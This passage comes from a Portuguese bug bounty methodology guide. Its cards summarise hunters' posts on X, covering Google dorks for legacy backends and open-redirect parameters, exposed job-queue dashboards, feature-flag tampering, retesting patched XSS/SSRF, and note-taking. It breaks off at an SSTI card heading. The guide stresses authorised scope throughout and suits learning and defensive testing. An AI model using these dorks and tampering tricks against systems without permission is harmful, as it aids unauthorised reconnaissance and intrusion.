### 381. ext:jsp|asp|aspx|pl|cfm|py|rb no domínio autorizado aponta backends legados ainda servidos

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** Extensões clássicas sobrevivem em microsites e integrações. Cada uma sugere um runtime (e uma família de bugs) diferente do frontend atual em React. Complementa ext:php (394) com o restante da família de extensões de servidor.

**Quando se aplica.** Quando o alvo é grande o bastante para ter legado, ou depois de um M&A.

**Como validar em alvo autorizado ou laboratório.** 1) Rode o dork no domínio in-scope. 2) Classifique os hits por runtime. 3) Teste com a metodologia daquele stack, baixa intensidade.

**Exemplo hipotético.** Hipótese: /legacy/report.aspx?id= ainda existe e fala com o mesmo banco do app novo.

**Evidência e critério de sucesso.** A URL e um teste autorizado mínimo.

**Armadilha e falso positivo.** Arquivos de documentação que só citam .aspx no texto podem poluir o índice.

**Fonte no X.** [@TakSec — 29/07/2023 — post](https://x.com/TakSec/status/1685360060481040386)

*Resumo fiel do post:* @TakSec: Google Dork de juicy endpoints — site:target.com ext:jsp | ext:asp | ext:aspx | ext:pl | ext:cfm | ext:py | ext:rb.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 382. Dork de parâmetros de open redirect (page, url, return, next, redir, redirect, target) — o inventário amplo depois do return_to

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** A 304 isolou return_to. Esta lista cobre os sinônimos que o índice já viu contendo http — um filtro extra contra parâmetros inofensivos. Não é a 304 com outro nome: são outros tokens e o refinador inurl:http.

**Quando se aplica.** Depois (ou em paralelo) ao dork de return_to, usando o fluxo de confirmação da 362.

**Como validar em alvo autorizado ou laboratório.** 1) Rode no domínio in-scope. 2) Confirme o redirect trocando o destino para o seu canário (362). 3) Encadeie só com autorização e impacto real.

**Exemplo hipotético.** Hipótese: /out?next=https://cdn.alvo.example aparece no índice e next aceita o seu canário.

**Evidência e critério de sucesso.** O Location antes e depois da troca.

**Armadilha e falso positivo.** inurl:http pega muita documentação. Confirme o comportamento, não o snippet do motor.

**Fonte no X.** [@TakSec — 29/01/2023 — post](https://x.com/TakSec/status/1619785014140616705)

*Resumo fiel do post:* @TakSec: Google Dork de open redirects com inurl:page= | url= | return= | next= | redir= | redirect= | target= (e page= de novo), mais inurl:& inurl:http e o site alvo, para achar parâmetros vulneráveis a OR.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 384. Fluxo de dork: comece com site:domínio, vá subtraindo (-www, -shop, -ir…) até sobrar o que é interessante

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** O índice do domínio inteiro é barulhento. Subtrair propriedades conhecidas é um zoom progressivo, não uma query única perfeita. Metodologia de uso do Google, distinta das dorks pontuais (304, 374, 376…). Ensinar o processo importa mais do que memorizar mais um operador.

**Quando se aplica.** No primeiro dia em um domínio grande e conhecido.

**Como validar em alvo autorizado ou laboratório.** 1) site:dominio. 2) Anote clusters (loja, IR, blog, suporte). 3) Subtraia-os um a um. 4) Investigue o que restar, respeitando o escopo.

**Exemplo hipotético.** Hipótese: depois de tirar www, shop e support, sobram pages.alvo.example/wiki e um host de status com paths antigos.

**Evidência e critério de sucesso.** A sequência de queries e o host que só apareceu no final.

**Armadilha e falso positivo.** Subtrair demais esconde o produto principal — que também precisa ser testado (338).

**Fonte no X.** [@TakSec — 21/12/2022 — post](https://x.com/TakSec/status/1605610328607186944)

*Resumo fiel do post:* @TakSec descreve o fluxo favorito: começar com site:<domínio>; remover coisas com -www; continuar lendo e removendo até chegar no que é divertido. Exemplo: site:tesla.com -www -shop -share -ir -mfa.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 385. Instância Sidekiq (e filas web parecidas) aberta na internet já foi bounty: procure o painel, não só o '200 da home'

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** Sidekiq, Flower, RQ dashboard e similares, sem autenticação, mostram jobs, argumentos e às vezes segredos. É information disclosure de alto valor e, em alguns setups, caminho para execução. O valor citado é do autor sobre aquele caso, não uma média. A dica útil é incluir painéis de fila no mapa (355), não só o frontend.

**Quando se aplica.** Em stacks Ruby/Rails ou quando o JS/certificado denuncia um host de worker.

**Como validar em alvo autorizado ou laboratório.** 1) Tente paths comuns de Sidekiq/filas só nos hosts in-scope, baixa intensidade. 2) Se o painel abrir sem login, capture um recorte mascarado (nome de job, não payloads de terceiros). 3) Não reexecute jobs nem apague filas.

**Exemplo hipotético.** Hipótese: workers.alvo.example/sidekiq lista filas e argumentos de e-mail da sua própria conta de teste.

**Evidência e critério de sucesso.** A URL do painel e o recorte mascarado.

**Armadilha e falso positivo.** O dork exato está no card/link; não o inventamos. Não trate um 401 do Sidekiq como achado.

**Fonte no X.** [@TakSec — 03/02/2020 — post](https://x.com/TakSec/status/1224409909657141248)

*Resumo fiel do post:* @TakSec relata um P2 de US$ 700 por uma instância Sidekiq aberta e oferece um Google Dork (ligado no post). Não transcrevemos o dork visual; a tese é a classe: painel de fila exposto.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 390. Existe um repositório de motores de busca além do Google (certs, devices, código, histórico, creds) — o mapa muda quando você troca o índice

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** Cada índice vê um recorte (certificados, dispositivos, dumps). Ficar só no Google é escolher um arquivo. A tese é a diversidade de índices, não a lista item a item do link. Metodologia de fontes, distinta das dorks pontuais do TakSec.

**Quando se aplica.** Quando o mapa do Google estagnou e o alvo ainda tem superfície óbvia não encontrada (355, 375).

**Como validar em alvo autorizado ou laboratório.** 1) Escolha um índice pertinente (certs, code, devices) entre os tipos que o post lista. 2) Consulte só identificadores do alvo autorizado. 3) Trate dumps de credenciais como disclosure a reportar, nunca como material para logar.

**Exemplo hipotético.** Hipótese: um índice de certificados revela um SAN interno ausente no enum DNS passivo.

**Evidência e critério de sucesso.** A query no índice escolhido e o hostname novo.

**Armadilha e falso positivo.** Índices de 'creds' e de dumps são campo minado legal e ético. Não baixe bases inteiras.

**Fonte no X.** [@therceman — 13/10/2022 — post](https://x.com/therceman/status/1580649662343938048)

*Resumo fiel do post:* @therceman aponta um repositório de search engines classificado: general, servers, vulnerability/exploit, attack surface, code, mail, domain/URL, DNS, certs, Wi-Fi, device, creds, threat intel, phones, web history e outros.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 394. site:alvo ext:php (o dork que o autor diz usar sempre) ainda encontra backends PHP quando a SPA atual escondeu os links

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** É a versão mais rasa e mais repetível da família PHP. Não exige inurl:& (376): encontra também scripts sem query string visível no índice (upload handlers, crons web, instaladores). Complementar à 376, não duplicata: 376 filtra os que já têm parâmetros; esta lista a superfície PHP inteira indexada.

**Quando se aplica.** No primeiro zoom do domínio, antes do recorte inurl:&.

**Como validar em alvo autorizado ou laboratório.** 1) Rode site:dominio ext:php. 2) Separe instaladores, backups e endpoints vivos. 3) Só então aplique 376 nos que tiverem query.

**Exemplo hipotético.** Hipótese: /wp-admin/install.php ou /legacy/export.php aparece sem parâmetros no índice e ainda responde.

**Evidência e critério de sucesso.** A lista de paths PHP e o status de um deles.

**Armadilha e falso positivo.** Mil hits em um WordPress enorme pedem priorização, não visita manual em todos.

**Fonte no X.** [@TakSec — 19/07/2023 — post](https://x.com/TakSec/status/1681499105984643072)

*Resumo fiel do post:* @TakSec: 'Google Dork I use every time' — site:target.com ext:php.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 395. OpenBugBounty e arquivos públicos de XSS/OR antigos são outro corpus — não o mesmo que reports do HackerOne

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** A 360 usa o HackerOne público. OpenBugBounty (e similares) guarda XSS/OR antigos, muitas vezes em programas que nunca estiveram no H1 ou que foram reportados de outro modo. O sink e o parâmetro podem continuar vivos. Mesma família (divulgação pública), corpus diferente — útil quando o alvo não tem reports no H1.

**Quando se aplica.** Depois ou em paralelo à 360, especialmente em alvos com presença antiga na web.

**Como validar em alvo autorizado ou laboratório.** 1) Substitua o alvo na query. 2) Leia o report público. 3) Reteste o parâmetro hoje, no escopo atual, com canário. 4) Encadeie OR residual só com autorização (360, 362).

**Exemplo hipotético.** Hipótese: um report de 2018 no OpenBugBounty cita /redir?url= num microsite que ainda existe e ainda redireciona.

**Evidência e critério de sucesso.** O link público e o reteste atual.

**Armadilha e falso positivo.** Arquivos antigos citam hosts que mudaram de dono. Confirme o escopo de hoje.

**Fonte no X.** [@TakSec — 26/07/2023 — post](https://x.com/TakSec/status/1684237580181839872)

*Resumo fiel do post:* @TakSec: Google Dork de XSS e open redirects divulgados — site:openbugbounty.org inurl:reports intext:"target."

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

## Metodologia manual

### 305. Na documentação, o que está marcado como proibido é lista de casos de teste — não só texto institucional

**Categoria:** Metodologia manual

**Princípio e por que importa.** A doc de papéis ('somente o owner pode apagar o workspace') é um oráculo de autorização. Se a UI esconde o botão mas a API aceita, a frase 'forbidden' virou o seu caso de teste. A 143/181 pedem RTFM em geral. Esta isola o recorte 'o que a doc marca como proibido' como hipótese de bypass.

**Quando se aplica.** Depois de achar docs, GUIAS de permissão, RBAC e seções 'cannot'/'not allowed'.

**Como validar em alvo autorizado ou laboratório.** 1) Extraia afirmações normativas (quem não pode o quê). 2) Tente a mesma ação na API com a conta de menor privilégio que você controla. 3) Se passar, o gap é doc versus enforcement.

**Exemplo hipotético.** Hipótese: a doc diz que membros não apagam projetos. DELETE /projects/{id} com a conta membro que você criou devolve 204.

**Evidência e critério de sucesso.** O trecho da doc e o request autorizado que a contradiz.

**Armadilha e falso positivo.** Doc desatualizada não é, sozinha, vulnerabilidade. O achado é o enforcement ausente.

**Fonte no X.** [@therceman — 18/09/2023 — post](https://x.com/therceman/status/1703853351396348150)

*Resumo fiel do post:* @therceman: passe tempo lendo a documentação; veja a descrição dos papéis e como o app funciona; encontre o que está marcado como forbidden e verifique se dá para contornar. Algumas vulnerabilidades só aparecem a partir da documentação.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 335. Strings featureFlag/flag no HTML: times fazem A/B e às vezes basta virar false→true (ou acrescentar um valor) para ganhar superfície

**Categoria:** Metodologia manual

**Princípio e por que importa.** Flags no cliente não são autorização. Se o backend respeita o valor que o HTML/JS mandou de volta, você acabou de abrir um módulo que o time achava 'desligado' para o seu papel. Decisão metodológica concreta (match-and-replace em flags), distinta de 'configure everything' (337) embora combine com ela.

**Quando se aplica.** Ao proxyar o primeiro carregamento autenticado da sua conta.

**Como validar em alvo autorizado ou laboratório.** 1) Busque featureFlag, feature_flag, flags, experiments no HTML/JS/JSON. 2) Inverta booleanos ou acrescente um identificador óbvio via match-and-replace. 3) Recarregue e veja o que nasceu (menus, endpoints). 4) Teste essas superfícies com as suas contas. 5) Se o backend ignorar o flag, não há achado — só UI.

**Exemplo hipotético.** Hipótese: flags: ["billing_v1"] no bootstrap. Você adiciona "export_csv" e surge POST /export, ainda limitado à sua conta — ou não limitado, e aí o teste de authZ começa.

**Evidência e critério de sucesso.** O JSON original, o modificado e o endpoint/UI novos.

**Armadilha e falso positivo.** Ligar um flag no cliente sem efeito no servidor não é vulnerabilidade. Não reporte 'encontrei um flag' sem impacto.

**Fonte no X.** [@Rhynorater — 15/11/2022 — post](https://x.com/Rhynorater/status/1592626153067798528)

*Resumo fiel do post:* @Rhynorater: olhe qualquer coisa que diga featureFlag ou flag no HTML. Muitas vezes há A/B testing e você liga a feature trocando false→true ou adicionando uma string a um array com match-and-replace. Mais features = mais escopo = mais bugs.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 337. Deixe o pedaço de escopo que você escolheu no estado mais configurado possível, leia a documentação toda e reserve 3× o tempo

**Categoria:** Metodologia manual

**Princípio e por que importa.** App 'zerado' esconde billing, SSO, webhooks e papéis. A superfície real aparece depois de preencher cada formulário, ligar cada integração permitida e ler a doc até o fim — e isso demora mais do que o calendário inicial admite. Complementa 338 (escolher a fatia) e 305 (o 'forbidden' da doc). Aqui o acento é configuração + tempo.

**Quando se aplica.** Depois de escolher a fatia (338), antes de declarar que 'não tem nada'.

**Como validar em alvo autorizado ou laboratório.** 1) Crie dados reais na sua conta: times, webhooks, SSO de laboratório, plano pago se a política e o orçamento permitirem (340). 2) Anote cookies e gadgets. 3) Leia a doc daquela fatia inteira. 4) Ajuste o tempo (o '3x' é o conselho do autor, não uma métrica mágica).

**Exemplo hipotético.** Hipótese: o app de 'notas' só mostra export CSV depois de você criar um workspace, convidar a segunda conta e ligar o complemento de billing — três passos que o tour inicial não pede.

**Evidência e critério de sucesso.** A lista do que você configurou e o endpoint que só então apareceu.

**Armadilha e falso positivo.** Configurar não autoriza sair do escopo. Documentação enorme não substitui o teste.

**Fonte no X.** [@Rhynorater — 10/10/2022 — post](https://x.com/Rhynorater/status/1579499232742232065)

*Resumo fiel do post:* @Rhynorater, numa thread sobre live hacking: faça o escopo escolhido ficar no estado mais configurado que encontrar (configure EVERYTHING); anote gadgets, features e cookies importantes; leia TODA a documentação desse escopo; multiplique por três o tempo que você queria gastar no app.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 338. Em escopo enorme (especialmente LHE), escolha uma fatia e vire especialista — cobertura rasa de tudo mata o rendimento

**Categoria:** Metodologia manual

**Princípio e por que importa.** A tentação é um recon leve em tudo para 'não perder os fáceis'. O autor descreve ter feito isso por anos até perceber que destruía a performance. Profundidade numa fatia vence amplitude teatral. Distinto da 020 (pare de pular de programa) e da 300 (não declare o alvo inexpugnável): aqui o viés é pulverizar um único programa/evento.

**Quando se aplica.** No kickoff de um LHE ou ao abrir um programa com dezenas de hosts/apps.

**Como validar em alvo autorizado ou laboratório.** 1) Liste as fatias (app web, API, mobile, admin, filial). 2) Escolha uma com base em familiaridade ou em o que ninguém na sala escolheu. 3) Ignore o 'tem bug em todo lugar' alheio (tweets seguintes da mesma thread). 4) Aplique 337 nessa fatia.

**Exemplo hipotético.** Hipótese: o evento tem 40 alvos. Você pega só o portal de parceiros, configura tudo (337) e encontra o IDOR de export — em vez de um 200 raso em 40 hosts.

**Evidência e critério de sucesso.** A fatia escolhida e o trabalho profundo nela, não a quantidade de subdomínios visitados.

**Armadilha e falso positivo.** Escolher mal a fatia acontece. Isso não autoriza voltar ao spray sem método; autoriza uma segunda escolha consciente.

**Fonte no X.** [@Rhynorater — 10/10/2022 — post](https://x.com/Rhynorater/status/1579499223523155968)

*Resumo fiel do post:* @Rhynorater abre a thread: 'Pick your portion'. Quando um live hacking event começa, você recebe uma missão de hackear uma quantidade enorme de escopo em pouco tempo. Escopos grandes já são difíceis no bounty normal; numa competição, pior.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 345. RFC como ferramenta: vá direto a Security Considerations e procure onde a implementação diverge da especificação

**Categoria:** Metodologia manual

**Princípio e por que importa.** A spec já listou abusos previsíveis (header injection, Unicode, forwarding). O bug de bounty muitas vezes é exatamente o desvio: o app faz o que a RFC disse para não fazer. Metodologia de pesquisa, distinta de RTFM do produto (305) — o texto normativo aqui é o padrão da internet, não o manual do vendor.

**Quando se aplica.** Ao testar parsers (HTTP, SMTP, OAuth, WebSockets, multipart) ou ao achar um comportamento 'estranho' que cheira a desvio.

**Como validar em alvo autorizado ou laboratório.** 1) Identifique o protocolo. 2) Abra a RFC e a seção Security Considerations (e errata). 3) Compare com o que o alvo autorizado faz. 4) O artigo ligado pode ter exemplos; não os inventamos se não os abrimos neste passo.

**Exemplo hipotético.** Hipótese: a RFC diz para rejeitar Content-Length e Transfer-Encoding conflitantes; o alvo aceita os dois — isso vira hipótese de desync (276), ancorada na spec.

**Evidência e critério de sucesso.** O parágrafo da RFC e o comportamento observado no alvo.

**Armadilha e falso positivo.** Nem todo desvio é impacto. A secção 'SHOULD' não é, sozinha, um Critical.

**Fonte no X.** [@intigriti — 30/10/2026 — post](https://x.com/intigriti/status/2116109620150256021)

*Resumo fiel do post:* @intigriti resume @EdOverflow sobre ler RFCs para hunters: encontre a RFC da tecnologia que você testa, vá direto à seção Security Considerations e procure onde a implementação se desvia da spec. Há artigo complementar ligado.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 348. Nas notas, registre a reação — não só o fato: é fácil explorar? em que contextos você já viu isso? como se chegam às precondições?

**Categoria:** Metodologia manual

**Princípio e por que importa.** A nota que só cola um endpoint vira arquivo morto. A nota que pergunta vira hipótese na sessão seguinte. A 235 trata do atrito de anotar; a 298 pede notas por feature e ângulo desktop/mobile. Esta define o conteúdo da nota (reação + perguntas).

**Quando se aplica.** Durante o reconhecimento e ao terminar cada feature.

**Como validar em alvo autorizado ou laboratório.** 1) Para cada fato (endpoint, flag, papel), escreva uma reação em forma de pergunta. 2) Marque as que ainda não testou. 3) Comece a sessão seguinte por elas (300).

**Exemplo hipotético.** Hipótese: você cola 'POST /export'. A reação: 'funciona no plano free? o CSV inclui a coluna e-mail de outro membro? preciso de CSRF?'. Três testes nascem da nota.

**Evidência e critério de sucesso.** Notas com perguntas em aberto, não só prints.

**Armadilha e falso positivo.** Copiar a metodologia de alguém para estruturar as suas é ok (396); copiar as notas privadas alheias sem permissão não é.

**Fonte no X.** [@InsiderPhD — 12/02/2022 — post](https://x.com/InsiderPhD/status/1492662273051172867)

*Resumo fiel do post:* @InsiderPhD: dica de note taking — registre seus pensamentos enquanto anota; tente não copiar só a informação, mas como você reage a ela (pergunte: é fácil explorar? que contextos você já viu? como alcançar essas condições?).

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 353. Um sistema de notas (leitura numa fila, ideias num zettel, projetos noutro lugar) é método, não fetiche de app

**Categoria:** Metodologia manual

**Princípio e por que importa.** O valor não são as marcas (Todoist/Notion/Obsidian), e sim a separação: fila de leitura ≠ ideias ligadas ≠ gestão de programas. Misturar tudo num bloco só faz a 348 falhar. A 348 diz o que escrever em cada nota. Esta diz como não deixar esse acervo virar um único arquivo infinito.

**Quando se aplica.** Quando as notas de vários programas começam a se perder ou você relê o mesmo artigo três vezes.

**Como validar em alvo autorizado ou laboratório.** 1) Separe 'para ler', 'ideia/hipótese' e 'projeto/programa'. 2) Use as ferramentas que você já tem — os nomes do post são exemplo. 3) Exporte o que importa para um lugar pesquisável.

**Exemplo hipotético.** Hipótese: artigos sobre postMessage entram na fila; a hipótese 'este widget não checa origin' vira um cartão ligado ao programa X; o Notion (ou similar) guarda o status do report.

**Evidência e critério de sucesso.** Você acha a hipótese em menos de um minuto na sessão seguinte.

**Armadilha e falso positivo.** Trocar de app todo mês é procrastinação, não método.

**Fonte no X.** [@InsiderPhD — 23/12/2022 — post](https://x.com/InsiderPhD/status/1606236941908774912)

*Resumo fiel do post:* @InsiderPhD descreve a metodologia atualizada de notas: o que quer ler vai para uma reading list (Todoist); notas de livros/PDF exportadas para o Obsidian; abordagem Zettelkasten para ideias; Notion para gestão de projetos e notas ricas, Obsidian para as notas principais.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 356. Um pipeline de caça cabe num parágrafo: mapa, recon, fingerprint, proxy, contas diferentes, APIs, mobile, anomalias, relatório

**Categoria:** Metodologia manual

**Princípio e por que importa.** É um fluxo de ponta a ponta, não uma técnica isolada. Serve de checklist de sessão para não pular o mobile (298) nem o relatório (347). Não fragmentamos cada verbo em uma ficha nova. O post já é a sequência.

**Quando se aplica.** Ao começar um programa novo ou ao perceber que você só fez 'recon de subdomínio' e parou.

**Como validar em alvo autorizado ou laboratório.** 1) Imprima a sequência do post na primeira página das notas. 2) Risque o que já fez nesta fatia (338). 3) O passo 'flip things around' é o convite a inverter papéis, métodos e flags (335).

**Exemplo hipotético.** Hipótese: você tinha JS e subdomínios, mas nunca andou o app com a conta B nem abriu o mobile — dois itens explícitos da lista.

**Evidência e critério de sucesso.** A lista riscadas nas notas.

**Armadilha e falso positivo.** O autor brinca que isso é 'o curso' dele. Não é desculpa para pular o item 'write a great report'.

**Fonte no X.** [@stokfredrik — 28/12/2021 — post](https://x.com/stokfredrik/status/1475887015262629893)

*Resumo fiel do post:* @stokfredrik resume: mapeie o alvo, recon, fingerprint, use um proxy, percorra o site principal com contas diferentes, identifique APIs e web services, colete dados, passe scripts, faça o mesmo no mobile, ache anomalias, inverta as coisas, escreva um ótimo relatório.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 364. Existe mercado para bypass de correção: XSS e SSRF 'já patchados' merecem um segundo olhar

**Categoria:** Metodologia manual

**Princípio e por que importa.** O patch mínimo (blocklist do seu payload antigo, filtro no parâmetro antigo) deixa o sink vivo. A 360 dá uma fonte (reports públicos); esta é a decisão de voltar ao ticket corrigido com outra hipótese. Não é 'o mesmo XSS de novo': é o hábito de retestar o fix com variação de contexto, não de endpoint aleatório.

**Quando se aplica.** Quando um report seu ou público foi fechado como resolved, ou quando o changelog cita 'escaped search parameter'.

**Como validar em alvo autorizado ou laboratório.** 1) Releia o que foi corrigido. 2) Varie encoding, posição (301) e sink irmão. 3) Se o fix for sólido, anote e siga. 4) Não assedie o programa no dia seguinte ao patch.

**Exemplo hipotético.** Hipótese: o ?q= agora escapa <>; o mesmo valor em ?lang= ou no header Referer ainda reflete cru.

**Evidência e critério de sucesso.** O comportamento pós-fix e a nova hipótese sustentada.

**Armadilha e falso positivo.** Retestar o payload idêntico no dia do patch costuma ser N/A. Espere e varie de verdade.

**Fonte no X.** [@Jhaddix — 03/07/2022 — post](https://x.com/Jhaddix/status/1543767596725518337)

*Resumo fiel do post:* @Jhaddix: há também um grande mercado para bypasses de correções de bugs. Fique bom em contornar proteções simples de XSS e SSRF.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 373. PHP continua relevante: WordPress e a maior parte das extensões são código aberto — ler esse código acha bugs que o scanner não vê

**Categoria:** Metodologia manual

**Princípio e por que importa.** Plugin de backup, membership e pasta de upload em WP é superfície enorme e legível. A habilidade é leitura de código, não 'explorar CVE genérico em massa'. O número 'quase 90%' é do autor; não o tratamos como estatística auditada. A tese útil é: o código está aí para ser lido no alvo autorizado.

**Quando se aplica.** Quando o fingerprint aponta WordPress ou outro CMS PHP in-scope, especialmente com plugins custom.

**Como validar em alvo autorizado ou laboratório.** 1) Identifique plugins e versões no alvo autorizado. 2) Leia o código correspondente (repo público ou cópia lícita). 3) Teste as hipóteses (authZ, upload, SQLi) só nesse alvo, com suas contas. 4) CVE conhecido: confirme versão e impacto real, sem reciclar exploit público às cegas (242).

**Exemplo hipotético.** Hipótese: o plugin de eventos do alvo tem um AJAX sem nonce e com IDOR de inscrição — você lê o php e testa com dois usuários seus.

**Evidência e critério de sucesso.** O trecho do código e o request autorizado.

**Armadilha e falso positivo.** Não saia atacando todas as instâncias WP da internet porque o plugin é público.

**Fonte no X.** [@therceman — 08/11/2022 — post](https://x.com/therceman/status/1589860824033943552)

*Resumo fiel do post:* @therceman: além de JavaScript e Python, você pode aprender PHP. O CMS mais popular, WordPress, usa PHP no backend e quase 90% das extensões são open source; conhecendo PHP você entende o código e acha bugs.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 387. Como iniciante, comece por bugs de controle de acesso — empresas assumem que ninguém vai pedir o que não é delas

**Categoria:** Metodologia manual

**Princípio e por que importa.** IDOR/BAC tem poucos pré-requisitos de encoding e alto retorno pedagógico: duas contas, um ID, uma pergunta. É um on-ramp melhor do que começar por WAF/XSS exótico. A 025 e várias fichas já ensinam IDOR. Esta é a decisão de currículo (por onde começar), sustentada no texto.

**Quando se aplica.** Nos primeiros programas, ou quando você se perde em wordlists e scanners.

**Como validar em alvo autorizado ou laboratório.** 1) Crie duas contas no alvo ou no lab oficial. 2) Percorra features e troque IDs (sem inventar um 'método de três requests' que o post não detalha além da ideia). 3) Só então parta para XSS com um lab, não com uma wordlist enorme em produção.

**Exemplo hipotético.** Hipótese: você passa a primeira semana só no fluxo de faturas com contas A e B no lab da PortSwigger e no programa escolhido, e só depois olha reflexão XSS.

**Evidência e critério de sucesso.** Notas de access control antes das notas de payload XSS.

**Armadilha e falso positivo.** O post menciona PayloadAllTheThings; listas são referência, não um spray em produção.

**Fonte no X.** [@goodboyaitch — 18/10/2026 — post](https://x.com/goodboyaitch/status/2111904542157607281)

*Resumo fiel do post:* @goodboyaitch: como hunter iniciante, comece por bugs de access control, porque as empresas sempre assumem que o usuário não tentará acessar o que não lhe pertence; dá para praticar isso no PortSwigger. Depois, caçe XSS (há listas de payloads) e aprenda bem os dois para ganhar confiança.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 392. Habilidades de cripto/DeFi praticam-se em labs oficiais (o post cita damnvulnerabledefi) — não na mainnet do programa sem autorização explícita

**Categoria:** Metodologia manual

**Princípio e por que importa.** Explorar contratos na mainnet 'para aprender' move dinheiro de verdade. Labs propositalmente vulneráveis existem para isso. A 250 já pediu para conferir se o repo e o contrato on-chain batem. Esta é a decisão de onde ensaiar a habilidade antes.

**Quando se aplica.** Antes de se inscrever num programa que inclui smart contracts, ou quando você quer acrescentar essa superfície com segurança.

**Como validar em alvo autorizado ou laboratório.** 1) Use o lab citado ou outro oficial. 2) Só então leia o escopo on-chain do programa (redes de teste versus mainnet, recompensas, regras de fork). 3) Nunca interaja com fundos de usuários.

**Exemplo hipotético.** Hipótese: você completa os challenges de reentrancy no lab e só depois lê o bug bounty do protocolo X, que autoriza uma testnet específica.

**Evidência e critério de sucesso.** O exercício no lab e a linha da policy do programa real.

**Armadilha e falso positivo.** Lab ≠ autorização para o protocolo que você admira no Twitter.

**Fonte no X.** [@therceman — 11/07/2022 — post](https://x.com/therceman/status/1546593374085447681)

*Resumo fiel do post:* @therceman: você pode praticar crypto hacking resolvendo challenges no site damnvulnerabledefi.xyz.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 396. Copiar a estrutura das notas de alguém é legítimo; cobrar o download das notas completas (ou assediar por elas) não é

**Categoria:** Metodologia manual

**Princípio e por que importa.** Estrutura é ensino; o caderno preenchido é trabalho. A 348 e a 353 falam do seu sistema. Esta define o limite ético em relação ao sistema alheio. Não é a 348 nem a 353 de novo: aquelas descrevem o seu sistema de notas; esta descreve o limite ético ao usar o sistema alheio.

**Quando se aplica.** Quando alguém publica um template ou um print parcial de notas, ou quando você sente vontade de pedir o vault inteiro.

**Como validar em alvo autorizado ou laboratório.** 1) Use o que foi compartilhado como esqueleto (pastas, perguntas). 2) Preencha com o seu alvo. 3) Não pressione por conteúdo não publicado.

**Exemplo hipotético.** Hipótese: um hunter mostra que separa 'hypotheses' e 'evidence'. Você copia essa divisão, não o arquivo do programa privado dele.

**Evidência e critério de sucesso.** As suas notas, escritas por você.

**Armadilha e falso positivo.** Pedir educadamente um template público é diferente de exigir o Notion inteiro.

**Fonte no X.** [@InsiderPhD — 28/06/2020 — post](https://x.com/InsiderPhD/status/1277268377833177090)

*Resumo fiel do post:* @InsiderPhD: não há nada de errado em copiar as notas das pessoas para estruturar as suas; o problema é assediar por links de download ou por uma forma de ver as notas completas. Elas têm o direito de manter partes da metodologia e dos recursos privadas.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

## APIs e GraphQL

### 311. Inventário de dialetos SSTI: se 7*7 vira 49, você tem avaliação de template — ainda não RCE

**Categoria:** APIs e GraphQL

